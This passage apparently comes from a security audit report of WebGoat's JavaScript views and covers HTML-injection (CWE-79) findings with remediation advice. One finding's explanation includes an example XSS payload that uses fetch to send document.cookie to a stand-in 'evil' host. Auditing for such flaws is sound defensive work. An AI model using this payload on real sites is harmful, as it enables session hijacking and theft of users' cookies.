- **Explanation**: `param` is concatenated into a string that is parsed as HTML and inserted into the lesson container. Any caller that passes externally influenced data (URL/query-derived value, stored lesson data, another assignment's response) gets HTML injection: e.g. `param = '<img src=x onerror=fetch("//evil/"+document.cookie)>'` results in arbitrary script execution in the app origin. Even though it is commented “for testing”, the method is part of the exported view API and reachable from any code that obtains the view instance.

### [LOW] Lesson content injected as raw HTML from server model
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```js
                this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The lesson body is rendered as trusted HTML. If any lesson authoring/import path (or a stored payload captured by an earlier injection, e.g. a stored-XSS assignment whose result is embedded in the lesson page) places attacker markup in `content`, it executes for every user opening the lesson. Combined with the other sinks above, this widens the XSS surface; content should be sanitized (allow-list HTML sanitizer) or rendered as text before insertion.
